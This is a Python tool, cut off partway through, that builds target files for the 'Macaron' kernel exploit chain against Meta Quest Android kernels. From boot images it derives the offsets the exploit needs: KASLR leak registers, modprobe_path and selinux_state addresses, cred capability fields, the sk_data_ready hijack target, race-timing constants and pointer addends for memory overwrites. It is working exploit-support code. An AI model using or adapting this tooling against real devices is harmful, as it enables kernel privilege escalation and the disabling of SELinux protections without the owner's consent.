#!/usr/bin/env python3
"""
gather_target.py - build a Macaron target JSON from a boot image (or raw kernel).

Extracts the kernel from an Android boot image, recovers its embedded BTF, converts the
kallsyms to an ELF with vmlinux-to-elf, and derives every offset the exploit needs:

  * kernel symbol offsets relative to _text (KASLR leak, udp_prot/init_net,
    selinux_state, modprobe_path, the sk_data_ready target (CFI "udp_lib_unhash.cfi_jt"
    stub or direct "udp_lib_unhash" when CFI is absent), the prepare_creds
    allocation callsite used by the perf cred leak)
  * struct layouts from BTF, or the built-in family layouts when BTF is absent
    (cred, sock_common, sock, sk_buff_head, inet_sock, udp_sock, selinux_state)
  * exploit tuning constants (race pacing, pointer addends inside modprobe_path)
  * per-kernel KASLR leak register, sk_data_ready target, and feature flags
    (CFI, io_uring, AF_UNIX stream order-3 reclaim)
  * the 4.19-only Q2/Quest Pro capability-bounding-set raise feature and its
    cap_inheritable/cap_bset cred offsets

  * for kernels built with CONFIG_KALLSYMS_ALL=n (older Quest 2/3/3S/Pro builds),
    recovers `_text`, `_ctype`, `udp_prot`, `init_net`, `selinux_state`, and
    `modprobe_path` directly from the boot image using struct layouts,
    fixed/initialized data signatures, and function-reference anchors.
  * for OTA kernels without embedded BTF (older Quest 2/3/Pro images),
    supplies the small set of struct layouts from a built-in 4.19/5.10 family
    profile and reads the image-specific `inet_sock.cmsg_flags` and
    `udp_sock.size` from code/data; no matching kernel source tree,
    System.map, or BTF package is required.

Inspired by fuguquest's port.py.

Examples:
  python3 tools/gather_target.py --boot q3_boot.img --build 53145330044500520 \\
      --name q3_53145330044500520 --model "Quest 3" --codename eureka
  python3 tools/gather_target.py --boot boot.img --device <serial>
  python3 tools/gather_target.py --kernel boot_unpack/boot/kernel --build ...

Optional environment overrides for tools:
  VMLINUX_TO_ELF, LLVM_NM, LLVM_OBJDUMP, PAHOLE, ADB
"""
import argparse
import hashlib
import json
import os
import re
import shutil
import struct
import subprocess
import sys
import tempfile

HERE = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.dirname(HERE)

ANDROID_BOOT_MAGIC = b"ANDROID!"
BTF_MAGIC = 0xEB9F

# Tuning defaults for the Macaron chain (hardware/timing, not kernel-build specific).
DEFAULT_EXPLOIT = {
    "max_attempts": 200000,
    "pool": 512,
    "scans": 64,
    "close_delay_us": 100,
    "spray": 8,
    "spin_base_ns": 1700,
    "spin_step_ns": 25,
    "spin_period": 21,
    "timer_ns": 2000,
    "v2_delta": 0x20,
    "scratch_addend": 0xE0,
}

# Stable Linux _ctype[] classification table (lib/ctype.c).  Used only as a
# boot-image signature for kernels built with CONFIG_KALLSYMS_ALL=n, where the
# data symbol is absent from kallsyms.  The table is identical across the 5.10
# builds checked here.
LINUX_CTYPE_TABLE = bytes.fromhex(
    "0808080808080808082828282828080808080808080808080808080808080808"
    "a010101010101010101010101010101004040404040404040404101010101010"
    "1041414141414101010101010101010101010101010101010101011010101010"
    "1042424242424202020202020202020202020202020202020202021010101008"
    "0000000000000000000000000000000000000000000000000000000000000000"
    "a010101010101010101010101010101010101010101010101010101010101010"
    "0101010101010101010101010101010101010101010101100101010101010102"
    "0202020202020202020202020202020202020202020202100202020202020202"
)

# Cached required struct layouts for OTA kernels that do not embed BTF.  These
# are the same arm64 ABI layouts used by the BTF-bearing kernels in each
# family.  The image-specific offsets that changed in early OTA kernels are
# still read from the image when BTF is absent: `inet_sock.cmsg_flags` from
# the ip_cmsg_recv_offset prologue and `udp_sock.size` from udp_prot.obj_size.
def _builtin_struct(size, fields):
    return size, {name: (off, 8) for name, off in fields.items()}


BUILTIN_LAYOUTS = {
    "5.10": {
        "cred": _builtin_struct(0xA8, {
            "securebits": 0x24,
            "cap_inheritable": 0x28,
            "cap_permitted": 0x30,
            "cap_effective": 0x38,
            "cap_bset": 0x40,
        }),
        "sock_common": _builtin_struct(0x88, {
            "skc_family": 0x10,
            "skc_portaddr_node": 0x18,
            "skc_prot": 0x28,
            "skc_net": 0x30,
            "skc_flags": 0x60,
            "skc_node": 0x68,
            "skc_refcnt": 0x80,
        }),
        "sock": _builtin_struct(0x348, {
            "sk_receive_queue": 0xD0,
            "sk_rmem_alloc": 0xE8,
            "sk_forward_alloc": 0x100,
            "sk_rcvbuf": 0x10C,
            "sk_filter": 0x110,
            "sk_data_ready": 0x2B8,
            "sk_reuseport_cb": 0x2E0,
        }),
        "sk_buff_head": _builtin_struct(0x18, {
            "prev": 0x8,
            "lock": 0x14,
        }),
        "inet_sock": _builtin_struct(0x418, {"cmsg_flags": 0x356}),
        "selinux_state": _builtin_struct(0x88, {
            "enforcing": 0x0,
            "checkreqprot": 0x1,
            "initialized": 0x2,
            "policycap": 0x3,
            "android_netlink_route": 0xB,
            "android_netlink_getneigh": 0xC,
            "status_page": 0x10,
            "avc": 0x48,
            "policy": 0x50,
        }),
        "proto": _builtin_struct(416, {
            "hash": 160,
            "unhash": 168,
            "obj_size": 304,
            "name": 360,
        }),
    },
    "4.19": {
        "cred": _builtin_struct(0xA8, {
            "securebits": 0x24,
            "cap_inheritable": 0x28,
            "cap_permitted": 0x30,
            "cap_effective": 0x38,
            "cap_bset": 0x40,
        }),
        "sock_common": _builtin_struct(0x88, {
            "skc_family": 0x10,
            "skc_portaddr_node": 0x18,
            "skc_prot": 0x28,
            "skc_net": 0x30,
            "skc_flags": 0x60,
            "skc_node": 0x68,
            "skc_refcnt": 0x80,
        }),
        "sock": _builtin_struct(0x320, {
            "sk_receive_queue": 0xC8,
            "sk_rmem_alloc": 0xE0,
            "sk_forward_alloc": 0xF8,
            "sk_rcvbuf": 0x104,
            "sk_filter": 0x108,
            "sk_data_ready": 0x2A0,
            "sk_reuseport_cb": 0x2C8,
        }),
        "sk_buff_head": _builtin_struct(0x18, {
            "prev": 0x8,
            "lock": 0x14,
        }),
        "inet_sock": _builtin_struct(0x3E8, {"cmsg_flags": 0x32E}),
        "selinux_state": _builtin_struct(0x20, {
            "disabled": 0x0,
            "enforcing": 0x1,
            "checkreqprot": 0x2,
            "initialized": 0x3,
            "policycap": 0x4,
            "android_netlink_route": 0xA,
            "android_netlink_getneigh": 0xB,
            "avc": 0x10,
            "ss": 0x18,
        }),
        "proto": _builtin_struct(424, {
            "hash": 168,
            "unhash": 176,
            "obj_size": 312,
            "name": 368,
        }),
    },
}


def die(msg):
    print("ERROR: " + msg, file=sys.stderr)
    sys.exit(1)


def run(argv):
    return subprocess.run(argv, capture_output=True, text=True)


def tool(name, env, candidates=()):
    v = os.environ.get(env)
    if v:
        if os.path.sep in v and not os.path.exists(v):
            die(f"{env}={v} does not exist")
        return v
    for c in candidates:
        if os.path.sep in c and os.path.exists(c):
            return c
        w = shutil.which(c)
        if w:
            return w
    die(f"required tool '{name}' not found (set {env})")


def sha256(b):
    return hashlib.sha256(b).hexdigest()


# --------------------------------------------------------------------------- boot image
def extract_kernel(img):
    """Return (kernel_bytes, info). Handles Android boot v0..v4 and raw kernels."""
    if img[:8] != ANDROID_BOOT_MAGIC:
        return img, {"format": "raw", "kernel_offset": 0, "kernel_size": len(img)}

    header_version = struct.unpack_from("<I", img, 40)[0]
    if header_version not in (0, 1, 2, 3, 4):
        header_version = 0  # offset 40 was dt_size on very old v0 headers
    kernel_size = struct.unpack_from("<I", img, 8)[0]
    if header_version >= 3:
        offset = 4096  # v3/v4 headers are 4096-byte aligned; kernel follows the header page
    else:
        offset = struct.unpack_from("<I", img, 36)[0]
        if offset < 2048 or offset > 65536 or (offset & (offset - 1)) != 0:
            die(f"bad boot image page_size={offset}")
    if kernel_size == 0 or offset + kernel_size > len(img):
        die(f"bad boot image: kernel_size={kernel_size} offset={offset} file={len(img)}")
    return img[offset:offset + kernel_size], {
        "format": "android_boot",
        "header_version": header_version,
        "kernel_offset": offset,
        "kernel_size": kernel_size,
    }


# --------------------------------------------------------------------------- BTF
def find_btf(blob):
    """Scan for the largest valid BTF header+payload (q3 kernels embed BTF in the Image)."""
    best = None
    pos = 0
    magic = struct.pack("<H", BTF_MAGIC) + b"\x01\x00"
    while True:
        i = blob.find(magic, pos)
        if i < 0:
            break
        if i + 24 <= len(blob):
            try:
                m, ver, flags, hdr_len, type_off, type_len, str_off, str_len = \
                    struct.unpack_from("<HBBIIIII", blob, i)
            except struct.error:
                m = 0
            if (m == BTF_MAGIC and ver == 1 and 24 <= hdr_len <= 64
                    and type_len > 0 and str_len > 0
                    and type_off == 0
                    and i + hdr_len + type_len + str_len <= len(blob)):
                total = hdr_len + type_len + str_len
                if best is None or total > best[1]:
                    best = (i, total, blob[i:i + total])
        pos = i + 1
    return best


def pull_btf_from_device(serial):
    adb = tool("adb", "ADB", ["adb"])
    tmp = tempfile.NamedTemporaryFile(delete=False, suffix=".btf")
    tmp.close()
    r = run([adb, "-s", serial, "pull", "/sys/kernel/btf/vmlinux", tmp.name])
    if r.returncode != 0 or os.path.getsize(tmp.name) == 0:
        os.unlink(tmp.name)
        return None
    b = open(tmp.name, "rb").read()
    os.unlink(tmp.name)
    return b if find_btf(b) else None


# --------------------------------------------------------------------------- symbols
def parse_nm(text):
    syms = {}
    for line in text.splitlines():
        f = line.split()
        if len(f) >= 3 and len(f[0]) == 16:
            try:
                syms.setdefault(f[2], int(f[0], 16))
            except ValueError:
                pass
    return syms


_INSN_RE = re.compile(r"^\s*([0-9a-f]+):\s+([a-z0-9.]+)\s*(.*)$")


def find_all_offsets(blob, needle):
    out = []
    pos = 0
    while True:
        i = blob.find(needle, pos)
        if i < 0:
            return out
        out.append(i)
        pos = i + 1


def _reg_key(s):
    m = re.fullmatch(r"[xw](\d+)", s.strip())
    return "x" + m.group(1) if m else None


def _scan_adrp_dataflow(dis, call_target=None, arg_reg="x0"):
    """Track ADRP/ADD/MOV register values in one disassembled function.

    Returns (target_ref_counts, call_arg_values).  target_ref_counts maps a
    resolved address to how many ADRP+ADD/MOV-derived references reached it.
    call_arg_values lists arg_reg values observed at direct BL calls to
    call_target.
    """
    vals = {}
    counts = {}
    call_args = []
    for line in dis.splitlines():
        m = _INSN_RE.match(line)
        if not m:
            continue
        op = m.group(2)
        args = m.group(3).strip()
        if op == "adrp":
            mm = re.match(r"(x\d+),\s*0x([0-9a-f]+)", args)
            if mm:
                vals[mm.group(1)] = int(mm.group(2), 16)
            continue
        if op == "add":
            mm = re.match(r"([xw]\d+),\s*([xw]\d+),\s*#(0x[0-9a-f]+|\d+)",
                          args)
            if mm:
                dst, src = _reg_key(mm.group(1)), _reg_key(mm.group(2))
                if src in vals:
                    v = vals[src] + int(mm.group(3), 0)
                    vals[dst] = v
                    counts[v] = counts.get(v, 0) + 1
                else:
                    vals.pop(dst, None)
                continue
        if op == "mov":
            mm = re.match(r"([xw]\d+),\s*([xw]\d+)", args)
            if mm:
                dst, src = _reg_key(mm.group(1)), _reg_key(mm.group(2))
                if src in vals:
                    vals[dst] = vals[src]
                else:
                    vals.pop(dst, None)
                continue
        if op == "orr":
            mm = re.match(r"([xw]\d+),\s*([xw]\d+),\s*xzr", args)
            if mm:
                dst, src = _reg_key(mm.group(1)), _reg_key(mm.group(2))
                if src in vals:
                    vals[dst] = vals[src]
                else:
                    vals.pop(dst, None)
                continue
        if op in ("ldr", "ldrb", "ldrh", "ldrsw", "ldp", "ldpsw"):
            for r in re.findall(r"[xw]\d+", args.split("[", 1)[0]):
                vals.pop(_reg_key(r), None)
            continue
        if op in ("bl", "blr", "blraa", "blraaz"):
            if op == "bl" and call_target is not None:
                mm = re.search(r"0x([0-9a-f]+)", args)
                if mm and int(mm.group(1), 16) == call_target:
                    call_args.append(vals.get(arg_reg))
            for i in range(19):
                vals.pop("x%d" % i, None)
            continue
        if op in ("str", "strb", "strh", "stp", "stlr", "stxr", "cmp", "cmn",
                  "tst", "cbz", "cbnz", "tbz", "tbnz", "b", "ret",
                  "paciasp", "autiasp", "nop", "yield"):
            continue
        mm = re.match(r"([xw]\d+)\b", args)
        if mm:
            vals.pop(_reg_key(mm.group(1)), None)
    return counts, call_args


def _disasm_function(objdump, elf, start, end):
    r = run([objdump, "-d", "--no-show-raw-insn",
             "--start-address=" + hex(start), "--stop-address=" + hex(end),
             elf])
    if r.returncode != 0:
        die(f"llvm-objdump failed on {elf}: {r.stderr.strip()[-500:]}")
    return r.stdout


def _next_text_end(text_addrs, start):
    return next((x for x in text_addrs if x > start), start + 0x4000)


def recover_inet_cmsg_flags(syms, elf_path, objdump):
    """Derive inet_sock.cmsg_flags from the ip_cmsg_recv_offset prologue.

    The function immediately reads inet->cmsg_flags (a u16) from its sk
    argument.  That offset moved between early and later 4.19 kernels, so read
    it from the actual image when no BTF is available.
    """
    if "ip_cmsg_recv_offset" not in syms:
        die("cannot derive inet_sock.cmsg_flags: ip_cmsg_recv_offset absent")
    start = syms["ip_cmsg_recv_offset"]
    dis = _disasm_function(objdump, elf_path, start, start + 0x200)
    sk_regs = {"x1"}
    candidates = []
    for line in dis.splitlines():
        m = _INSN_RE.match(line)
        if not m:
            continue
        op = m.group(2)
        args = m.group(3).strip()
        if op in ("bl", "blr"):
            for i in range(19):
                sk_regs.discard(f"x{i}")
            continue
        if op == "mov":
            mm = re.match(r"(x\d+),\s*(x\d+)$", args)
            if mm:
                if mm.group(2) in sk_regs:
                    sk_regs.add(mm.group(1))
                else:
                    sk_regs.discard(mm.group(1))
            continue
        if op in ("ldrh", "ldrsh"):
            mm = re.match(r"w\d+,\s*\[(x\d+)(?:,\s*#(0x[0-9a-f]+|\d+))?\]",
                          args)
            if mm:
                off = int(mm.group(2), 0) if mm.group(2) else 0
                if off >= 0x100:
                    candidates.append(off)
                    if mm.group(1) in sk_regs:
                        return off
    if candidates:
        uniq = sorted(set(candidates))
        if len(uniq) == 1:
            return uniq[0]
    die("could not derive inet_sock.cmsg_flags from ip_cmsg_recv_offset")


def locate_uevent_helper(syms, text_addrs, elf_path, objdump, text):
    """Find the 256-byte uevent_helper[] scratch array without data symbols.

    Its store/show accessors reference it directly.  This is only needed when
    modprobe_path's low address byte cannot satisfy Macaron's pointer-addend
    constraints (all 8-byte writes must stay inside the 256-byte array).
    """
    if "uevent_helper" in syms:
        return syms["uevent_helper"]
    etext = syms.get("_etext", text)
    for fn in ("uevent_helper_store", "uevent_helper_show"):
        if fn not in syms:
            continue
        start = syms[fn]
        dis = _disasm_function(objdump, elf_path, start,
                               _next_text_end(text_addrs, start))
        counts, _ = _scan_adrp_dataflow(dis)
        cands = sorted({a for a in counts
                        if etext < a < text + 0x10000000})
        if len(cands) == 1:
            return cands[0]
    return None

def find_shifted_modprobe_base(actual_off, v2_delta, scratch_addend):
    """Try shifting the scratch base within modprobe_path[256] when the
    natural offset's low byte yields addends that leave the array.

    Returns (base_off, cap_addend, init_addend, scratch_addend_used) or None.
    """
    if ((0xCF + v2_delta) & 0xFF) != 0xEF:
        return None
    for delta in range(-192, 193):
        base_off = actual_off + delta
        if base_off < 0:
            continue
        low = base_off & 0xFF
        ca = (0xCF - low) & 0xFF
        ia = (0x01 - low) & 0xFF
        if ca + v2_delta + 8 > 256 or ia + 8 > 256:
            continue
        next1_rel = delta + ca
        next2_rel = delta + ca + v2_delta
        init_rel = delta + ia
        scratch_candidates = [scratch_addend]
        for sa in range(0, 249, 8):
            if sa not in scratch_candidates:
                scratch_candidates.append(sa)
        for sa in scratch_candidates:
            if sa + 8 > 256:
                continue
            scratch_rel = delta + sa
            ok = True
            for rel in (next1_rel, next2_rel, init_rel, scratch_rel):
                start = rel + 8          # hlist: next->pprev = pprev writes at next+8
                if start < 0 or start + 8 > 256:
                    ok = False
                    break
            if ok:
                return base_off, ca, ia, sa
    return None

def recover_missing_data_symbols(syms, kernel, text, elf_path, objdump,
                                 text_addrs, get_struct, check_udp_size):
    """Recover data symbols omitted by CONFIG_KALLSYMS_ALL=n from the image."""
    recovered = []

    if "_ctype" not in syms:
        hits = find_all_offsets(kernel, LINUX_CTYPE_TABLE)
        cands = [text + o for o in hits
                 if o + len(LINUX_CTYPE_TABLE) <= len(kernel)]
        if len(cands) > 1 and "process_preds" in syms:
            dis = _disasm_function(objdump, elf_path, syms["process_preds"],
                                   _next_text_end(text_addrs,
                                                  syms["process_preds"]))
            counts, _ = _scan_adrp_dataflow(dis)
            matched = [a for a in cands if a in counts]
            if len(matched) == 1:
                cands = matched
        if len(cands) != 1:
            die(f"could not uniquely locate _ctype from boot image (table "
                f"occurrences={len(cands)})")
        syms["_ctype"] = cands[0]
        recovered.append(("_ctype", cands[0]))

    if "modprobe_path" not in syms:
        offs = find_all_offsets(kernel, b"/sbin/modprobe\x00")
        if len(offs) != 1:
            die(f"could not uniquely locate modprobe_path from boot image "
                f"(string occurrences={len(offs)})")
        syms["modprobe_path"] = text + offs[0]
        recovered.append(("modprobe_path", syms["modprobe_path"]))

    if "udp_prot" not in syms:
        proto_size, pfields = get_struct("proto")
        udp_size = None
        if check_udp_size:
            udp_size, _ = get_struct("udp_sock")
        name_off = need(pfields, "name", "proto")
        obj_size_off = need(pfields, "obj_size", "proto")
        unhash_off = need(pfields, "unhash", "proto")
        hash_off = need(pfields, "hash", "proto")
        unhash_fn = syms.get("udp_lib_unhash.cfi_jt",
                             syms.get("udp_lib_unhash"))
        hash_fn = syms.get("udp_lib_hash.cfi_jt", syms.get("udp_lib_hash"))
        cands = []
        for pos in find_all_offsets(kernel, b"UDP\x00"):
            base_off = pos - name_off
            if base_off < 0 or base_off + proto_size > len(kernel):
                continue
            # struct proto.name is a NUL-padded 32-byte field.  This rejects
            # unrelated strings that merely contain "UDP\0" (e.g. a rodata
            # string table followed by other text).
            if any(kernel[pos + 4:pos + 32]):
                continue
            # Raw arm64 Images built with RELA relocations have zero function
            # pointers in struct proto until the loader applies relocations.
            # Validate pointers that are present, but tolerate the all-zero
            # pre-relocation form (obj_size still identifies the real object).
            bad_ptr = False
            for off, fn in ((unhash_off, unhash_fn), (hash_off, hash_fn)):
                if fn is None:
                    continue
                v = struct.unpack_from("<Q", kernel, base_off + off)[0]
                if v and v != fn:
                    bad_ptr = True
                    break
            if bad_ptr:
                continue
            v = struct.unpack_from("<I", kernel, base_off + obj_size_off)[0]
            if udp_size is not None:
                if v != udp_size:
                    continue
            elif not (0x100 <= v <= 0x2000 and (v & 0x3F) == 0):
                continue
            cands.append(text + base_off)
        if len(cands) != 1:
            die(f"could not uniquely locate udp_prot from boot image "
                f"(validated struct candidates={len(cands)})")
        syms["udp_prot"] = cands[0]
        recovered.append(("udp_prot", cands[0]))

    if "init_net" not in syms:
        if "net_ns_init" not in syms or "setup_net" not in syms:
            die("cannot recover init_net: net_ns_init/setup_net symbols absent")
        start = syms["net_ns_init"]
        dis = _disasm_function(objdump, elf_path, start,
                               _next_text_end(text_addrs, start))
        _, calls = _scan_adrp_dataflow(dis, syms["setup_net"], "x0")
        vals = sorted({v for v in calls
                       if v and text < v < text + 0x10000000})
        if len(vals) != 1:
            die(f"could not recover init_net from net_ns_init/setup_net "
                f"call argument (candidates={len(vals)})")
        syms["init_net"] = vals[0]
        recovered.append(("init_net", vals[0]))

    if "selinux_state" not in syms:
        if "selinux_setprocattr" not in syms:
            die("cannot recover selinux_state: selinux_setprocattr absent")
        start = syms["selinux_setprocattr"]
        dis = _disasm_function(objdump, elf_path, start,
                               _next_text_end(text_addrs, start))
        counts, _ = _scan_adrp_dataflow(dis)
        etext = syms.get("_etext", text)
        items = [(c, a) for a, c in counts.items()
                 if a > etext and text < a < text + 0x10000000]
        if not items:
            die("could not recover selinux_state from selinux_setprocattr")
        best = max(c for c, a in items)
        cands = sorted({a for c, a in items if c == best})
        if best < 3 or len(cands) != 1:
            die(f"ambiguous selinux_state recovery (best refs={best}, "
                f"candidates={len(cands)})")
        syms["selinux_state"] = cands[0]
        recovered.append(("selinux_state", cands[0]))

    for name, addr in recovered:
        print(f"[+] recovered {name} from boot image: {addr:#x} "
              f"(offset {addr - text:#x})")
    return recovered


def find_prepare_creds_callsite(objdump, elf, prepare_creds, kmem_cache_alloc):
    """The perf tracepoint call_site for the cred allocation is the return address
    (instruction after the bl) of the kmem_cache_alloc call inside prepare_creds."""
    r = run([objdump, "-d", "--start-address=" + hex(prepare_creds),
             "--stop-address=" + hex(prepare_creds + 0x200), elf])
    for line in r.stdout.splitlines():
        m = re.match(r"\s*([0-9a-f]+):\s+[0-9a-f]+\s+bl\s+0x([0-9a-f]+)", line)
        if not m:
            continue
        addr = int(m.group(1), 16)
        target = int(m.group(2), 16)
        if target == kmem_cache_alloc:
            return addr + 4
    return None


def find_ctype_register(objdump, elf, func_addr, ctype_addr, func_end):
    """Find the GPR loaded with the address of _ctype in process_preds.

    The malformed-filter WARN dumps all GPRs.  Compilers keep _ctype in a
    callee-saved register across the WARN path, so the target JSON records that
    register for the KASLR leak (x28 on 5.10, x22 on the 4.19 builds here).
    """
    r = run([objdump, "-d", "--start-address=" + hex(func_addr),
             "--stop-address=" + hex(func_end), elf])
    pages = {}
    reg = None
    for line in r.stdout.splitlines():
        m = re.match(r"\s*([0-9a-f]+):\s+[0-9a-f]+\s+adrp\s+(x\d+),\s+0x([0-9a-f]+)", line)
        if m:
            pages[m.group(2)] = int(m.group(3), 16)
            continue
        m = re.match(r"\s*([0-9a-f]+):\s+[0-9a-f]+\s+add\s+(x\d+),\s+(x\d+),\s+#(0x[0-9a-f]+|\d+)",
                     line)
        if m and m.group(3) in pages and \
                pages[m.group(3)] + int(m.group(4), 0) == ctype_addr:
            reg = m.group(2)
    return reg


# --------------------------------------------------------------------------- BTF structs
def pahole_struct(pahole, btf, name):
    r = run([pahole, "-F", "btf", "-C", name, btf])
    if r.returncode != 0 or not r.stdout.strip():
        die(f"pahole failed for struct {name}: {r.stderr.strip()}")
    size = None
    fields = {}
    for line in r.stdout.splitlines():
        m = re.search(r"/\*\s*size:\s*(\d+)", line)
        if m:
            size = int(m.group(1))
        if ";" not in line or "/*" not in line:
            continue
        lhs, rest = line.split(";", 1)
        if "/*" not in rest:
            continue
        comment = rest.split("/*", 1)[1].split("*/", 1)[0].strip()
        if ":" in comment:       # bitfield (e.g. "544: 1  1")
            continue
        m = re.match(r"(\d+)\s+(\d+)$", comment)
        if not m:
            continue
        off, sz = int(m.group(1)), int(m.group(2))
        fp = re.search(r"\(\*\s*([A-Za-z_]\w*)\s*\)", lhs)
        if fp:
            fname = fp.group(1)
        else:
            t = lhs.strip()
            t = re.sub(r"\[[^\]]*\]\s*$", "", t).strip()
            if not t or "{" in t:
                continue
            # skip nested struct/union closing lines like "} sk_backlog"
            t = t.lstrip("}").strip()
            if not t:
                continue
            fname = re.split(r"[\s*]+", t)[-1]
        if re.fullmatch(r"[A-Za-z_]\w*", fname):
            fields.setdefault(fname, (off, sz))
    if size is None:
        # pahole may omit the size comment for some types; derive from last field
        if fields:
            size = max(o + s for o, s in fields.values())
        else:
            die(f"could not parse size of struct {name}")
    return size, fields


def need(fields, name, struct):
    if name not in fields:
        die(f"struct {struct}: required field '{name}' not found")
    return fields[name][0]


# --------------------------------------------------------------------------- main
def main():
    ap = argparse.ArgumentParser(
        description="Extract Macaron target offsets from a boot image and emit a target JSON.")
    src = ap.add_mutually_exclusive_group(required=True)
    src.add_argument("--boot", help="Android boot image (v0..v4)")
    src.add_argument("--kernel", help="raw arm64 kernel Image (or ELF)")
    ap.add_argument("--btf", help="BTF blob override (else extract from kernel; else adb from --device)")
    ap.add_argument("--name", help="target name (default q3_<build> or q3_<kernel release>)")
    ap.add_argument("--build", default="", help="build incremental (e.g. 53145330044500520)")
    ap.add_argument("--model", default="", help="device model string")
    ap.add_argument("--codename", default="", help="device codename")
    ap.add_argument("--security-patch", default="", help="security patch level")
    ap.add_argument("--device", default="", help="adb serial for build/model props (and BTF fallback)")
    ap.add_argument("--out", default=os.path.join(REPO, "targets"), help="output directory")
    ap.add_argument("--fake-page-size", type=lambda x: int(x, 0), default=32768,
                    help="UDP slab order-3 page size (default 32768)")
    ap.add_argument("--attr-len", type=lambda x: int(x, 0), default=8192,
                    help="datagram/filter length (default 8192)")
    ap.add_argument("--exploit-tuning", help="JSON file with exploit tuning overrides")
    ap.add_argument("--keep-temp", action="store_true")
    a = ap.parse_args()

    vmlinux_to_elf = tool("vmlinux-to-elf", "VMLINUX_TO_ELF",
                          ["/home/henry/vmlinuxenv/bin/vmlinux-to-elf", "vmlinux-to-elf"])
    llvm_nm = tool("llvm-nm", "LLVM_NM", ["llvm-nm"])
    llvm_objdump = tool("llvm-objdump", "LLVM_OBJDUMP", ["llvm-objdump"])
    pahole = tool("pahole", "PAHOLE", ["pahole"])

    path = os.path.abspath(a.boot or a.kernel)
    if not os.path.isfile(path):
        die(f"input not found: {path}")
    img = open(path, "rb").read()
    build = a.build
    model = a.model
    codename = a.codename
    secpatch = a.security_patch

    # optional device props (build number is not stored in the kernel image)
    if a.device:
        adb = tool("adb", "ADB", ["adb"])

        def prop(name):
            r = run([adb, "-s", a.device, "shell", "getprop", name])
            return r.stdout.strip() if r.returncode == 0 else ""

        build = build or prop("ro.build.version.incremental")
        model = model or prop("ro.product.model")
        codename = codename or prop("ro.product.device")
        secpatch = secpatch or prop("ro.build.version.security_patch")
        uname_r = ""
        r = run([adb, "-s", a.device, "shell", "uname", "-r"])
        if r.returncode == 0:
            uname_r = r.stdout.strip()

    wd = tempfile.mkdtemp(prefix="q3gather_")
    try:
        kernel, kinfo = extract_kernel(img)
        kernel_sha = sha256(kernel)
        kpath = os.path.join(wd, "kernel.bin")
        open(kpath, "wb").write(kernel)

        is_elf = kernel[:4] == b"\x7fELF"
        elf_path = os.path.join(wd, "vmlinux.elf")
        if is_elf:
            shutil.copyfile(kpath, elf_path)
        else:
            r = run([vmlinux_to_elf, kpath, elf_path])
            if r.returncode != 0 or not os.path.exists(elf_path):
                die("vmlinux-to-elf failed: " + (r.stderr or r.stdout)[-800:])
        elf = open(elf_path, "rb").read()

        # kernel banner / release (parsed before BTF so a BTF-less image can
        # select its built-in family layout)
        banner = None
        release = None
        for blob in (kernel, elf):
            for m in re.finditer(rb"Linux version ([0-9]+\.[^\s(]+)", blob):
                end = blob.find(b"\x00", m.start())
                if end < 0 or end - m.start() > 1024:
                    continue
                s = blob[m.start():end].decode("utf-8", "replace")
                if len(s) > 40 and ("#" in s or "SMP" in s):
                    if banner is None or len(s) > len(banner):
                        release = m.group(1).decode()
                        banner = s
            if banner:
                break
        if a.device and release and uname_r and uname_r != release:
            print(f"[!] WARNING: device uname -r = {uname_r}, image kernel = {release}")

        family = None
        if release:
            fm = re.match(r"(\d+\.\d+)", release)
            if fm:
                family = fm.group(1)

        # BTF: --btf override, embedded in raw kernel, embedded in ELF, or pulled from device
        btf = None
        btf_src = None
        if a.btf:
            btf = open(a.btf, "rb").read()
            if not find_btf(btf):
                die(f"{a.btf} is not a valid BTF blob")
            btf_src = "file"
        if btf is None:
            hit = find_btf(kernel)
            if hit:
                btf = hit[2]
                btf_src = f"kernel+{hit[0]:#x}"
        if btf is None:
            hit = find_btf(elf)
            if hit:
                btf = hit[2]
                btf_src = f"elf+{hit[0]:#x}"
        if btf is None and a.device:
            btf = pull_btf_from_device(a.device)
            if btf:
                btf_src = "device:/sys/kernel/btf/vmlinux"
        if btf is None:
            if family not in BUILTIN_LAYOUTS:
                die("no BTF found in the kernel image and no built-in struct "
                    f"layouts for kernel release {release!r}; pass --btf <file> "
                    "(e.g. pulled from /sys/kernel/btf/vmlinux) or --device <serial>")
            btf_src = f"builtin-{family}-layouts"
            print(f"[!] no embedded BTF: using built-in {family} required struct "
                  "layout fallback (no kernel source required)")
        btf_path = None
        if btf is not None:
            btf_path = os.path.join(wd, "vmlinux.btf")
            open(btf_path, "wb").write(btf)
        if btf_path:
            def get_struct(name):
                return pahole_struct(pahole, btf_path, name)
        else:
            def get_struct(name):
                if name not in BUILTIN_LAYOUTS[family]:
                    die(f"built-in {family} layout has no struct {name}")
                return BUILTIN_LAYOUTS[family][name]

        # symbols / image base
        nm = run([llvm_nm, elf_path])
        if nm.returncode != 0:
            die("llvm-nm failed: " + nm.stderr.strip()[-500:])
        syms = parse_nm(nm.stdout)
        if "_text" not in syms and "_stext" in syms and len(elf) >= 20:
            # CONFIG_KALLSYMS_ALL=n omits _text (and data symbols) from
            # kallsyms.  vmlinux-to-elf may then base the image at _stext.
            # The arm64 link base is 64 KiB aligned on 4.19 and 2 MiB aligned
            # on 5.10; align _stext down and rebuild the ELF at the true base so
            # disassembly addresses line up with the kernel bytes.
            e_machine = struct.unpack_from("<H", elf, 18)[0]
            if e_machine == 183:  # EM_AARCH64
                stext = syms["_stext"]
                rel = release or ""
                if rel.startswith("4.19"):
                    text_base = stext & ~0xFFFF
                elif rel.startswith("5.10"):
                    text_base = stext & ~0x1FFFFF
                else:
                    text_base = stext & ~0x1FFFFF
                if text_base and 0 < stext - text_base < 0x200000:
                    base_elf = os.path.join(wd, "vmlinux.base.elf")
                    rb = run([vmlinux_to_elf, kpath, base_elf,
                              "--base-address", format(text_base, "x")])
                    if rb.returncode == 0 and os.path.exists(base_elf):
                        elf_path = base_elf
                        elf = open(elf_path, "rb").read()
                        nm = run([llvm_nm, elf_path])
                        syms = parse_nm(nm.stdout)
                        syms["_text"] = text_base
                        print(f"[+] KALLSYMS_ALL=n: inferred _text={text_base:#x} "
                              f"from _stext={stext:#x} ({rel.split('-')[0]})"
                              f"; re-based ELF for disassembly")
        if "_text" not in syms:
            die("missing kernel symbol _text (could not infer the arm64 image "
                "base from _stext)")

        text = syms["_text"]
        text_addrs = []
        for line in nm.stdout.splitlines():
            f = line.split()
            if len(f) >= 3 and len(f[0]) == 16 and f[1] in ("t", "T"):
                try:
                    text_addrs.append(int(f[0], 16))
                except ValueError:
                    pass
        text_addrs = sorted(set(text_addrs))

        recover_missing_data_symbols(syms, kernel, text, elf_path,
                                     llvm_objdump, text_addrs, get_struct,
